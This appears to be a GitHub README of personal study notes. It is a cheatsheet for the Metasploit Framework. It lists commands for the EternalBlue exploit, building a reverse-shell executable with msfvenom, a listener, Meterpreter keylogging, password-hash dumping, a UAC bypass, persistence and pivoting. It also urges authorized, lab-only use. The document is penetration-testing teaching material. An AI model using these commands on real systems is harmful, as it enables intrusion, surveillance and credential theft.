# 💣 Metasploit Cheatsheet & Practical Guide  
A concise yet powerful reference for Metasploit usage, covering essential commands, exploitation workflow, and advanced penetration testing techniques.

---

# 💣 Metasploit Framework – Complete Notes (Basics → Advanced)

This repository documents my hands-on learning of the Metasploit Framework, one of the most powerful tools used in penetration testing and ethical hacking.

---

## 📌 What is Metasploit?

Metasploit Framework is an open-source penetration testing tool developed by Rapid7. It helps security professionals identify, exploit, and validate vulnerabilities in systems.

---

## ⚙️ Installation

### 🔹 Kali Linux
```bash
msfconsole
```

### 🔹 Ubuntu/Debian
```bash
curl https://raw.githubusercontent.com/rapid7/metasploit-framework/master/msfinstall | sudo bash
```

---

## 🚀 Starting Metasploit
```bash
msfconsole
```

### Basic Commands
```bash
help        # Show help menu  
version     # Show version  
exit        # Exit Metasploit  
clear       # Clear screen  
```

---

## 📚 Metasploit Architecture

### 🔹 Modules

- Exploit → Takes advantage of vulnerabilities  
- Payload → Code executed after exploitation  
- Auxiliary → Scanning, fuzzing, enumeration  
- Post → Post-exploitation tasks  
- Encoder → Obfuscate payloads  
- NOPS → No-operation instructions  

---

## 🔄 Exploitation Workflow

1. Reconnaissance  
   - Identify target (IP, services)  

2. Scanning  
   - Use Nmap or auxiliary modules  

3. Exploit Search  
   - search smb  
   - search cve  

4. Exploitation  
   - use exploit module  
   - set payload and options  
   - run exploit  

5. Post-Exploitation  
   - Meterpreter access  
   - privilege escalation  
   - data extraction  

6. Maintaining Access  
   - persistence  
   - pivoting  

7. Cleanup  
   - remove traces (in real engagements)  

---

## 🔍 Searching for Exploits
```bash
search smb  
search type:exploit platform:windows  
search cve:2017  
```

---

## 🎯 Selecting and Using Modules
```bash
use exploit/windows/smb/ms17_010_eternalblue  
info  
```

---

## ⚡ Setting Options
```bash
show options  
set RHOSTS <target_ip>  
set RPORT 445  
set LHOST <your_ip>  
set LPORT 4444  
```

---

## 💥 Running Exploit
```bash
exploit
```
# or
```bash
run
```

---

## 🧠 Payloads

### Types of Payloads
- Singles → Self-contained  
- Stagers → Small payload to download larger one  
- Stages → Larger payload delivered by stager  

### Example
```bash
set payload windows/meterpreter/reverse_tcp  
```

---

## 🔗 Common Payloads
```bash
windows/meterpreter/reverse_tcp
windows/shell/reverse_tcp
linux/x86/meterpreter/reverse_tcp
```

---

## 🎮 Meterpreter (Post-Exploitation Shell)

### Basic Commands
```bash
sysinfo  
getuid  
pwd  
ls  
cd  
```

---

### File Operations
```bash
download file.txt  
upload shell.exe  
```

---

### Process Management
```bash
ps  
migrate <pid>  
kill <pid>  
```

---

### Privilege Escalation
```bash
getsystem  
```

---

## 📡 Networking Commands
```bash
ipconfig  
route  
portfwd add -l 8080 -p 80 -r <target_ip>  
```

---

## 📷 Screenshot & Keylogging
```bash
screenshot  
keyscan_start  
keyscan_dump  
keyscan_stop  
```

---

## 🔐 Password Dumping
```bash
hashdump  
```

---

## 🧪 Auxiliary Modules (Scanning & Enumeration)

### Port Scanning
```bash
use auxiliary/scanner/portscan/tcp  
set RHOSTS <target_ip>  
run  
```

---

### SMB Enumeration
```bash
use auxiliary/scanner/smb/smb_version  
run  
```

---

## 🛠️ msfvenom (Payload Generator)

### Create Payload
```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=<your_ip> LPORT=4444 -f exe > shell.exe  
```

### Formats
- exe  
- apk  
- elf  
- raw  

---

## 🎯 Multi Handler (Listener)
```bash
use exploit/multi/handler  
set payload windows/meterpreter/reverse_tcp  
set LHOST <your_ip>  
set LPORT 4444  
run  
```

---

## 🔄 Session Management
```bash
sessions -l          # List sessions  
sessions -i 1        # Interact with session  
sessions -k 1        # Kill session  
background           # Background session  
```

---

## 🔼 Privilege Escalation (Advanced)
```bash
use exploit/windows/local/bypassuac  
set SESSION 1  
run  
```

---

## 🧱 Persistence (Advanced)
```bash
run persistence -U -i 10 -p 4444 -r <your_ip>  
```

---

## 🕵️ Post-Exploitation Modules
```bash
use post/windows/gather/hashdump  
use post/windows/manage/autoroute  
```

---

## 🌐 Database Commands
```bash
db_status  
db_nmap -sV <target_ip>  
hosts  
services  
```

---

## 🧬 Pivoting (Advanced)
```bash
run autoroute -s 192.168.1.0/24  
```

---

## 🧠 Pro Tips

- Always verify exploit compatibility before running  
- Use `show options` carefully — missing parameters = failed exploit  
- Start with scanning before exploitation  
- Use `sessions` effectively to manage multiple targets  
- Combine Metasploit with tools like Nmap for better results  

---

## ⚠️ Best Practices

- Always have permission before testing  
- Use in legal environments only  
- Practice in labs like TryHackMe or Hack The Box  
- Never attack real systems without authorization  

---

## 🎯 Learning Outcome

- Understanding exploitation lifecycle  
- Hands-on vulnerability testing  
- Real-world penetration testing workflow  

---

## 🚀 Future Learning

- Advanced exploitation techniques  
- Custom exploit development  
- AV evasion techniques  
- Red Team operations  

---

## 📌 Conclusion

The Metasploit Framework is more than just an exploitation tool — it provides a structured approach to understanding vulnerabilities, exploitation techniques, and post-exploitation strategies.

Through hands-on practice, it helps bridge the gap between theoretical cybersecurity knowledge and real-world offensive security skills.

---

## ✨ This repository is continuously evolving as I learn and explore more advanced Metasploit techniques.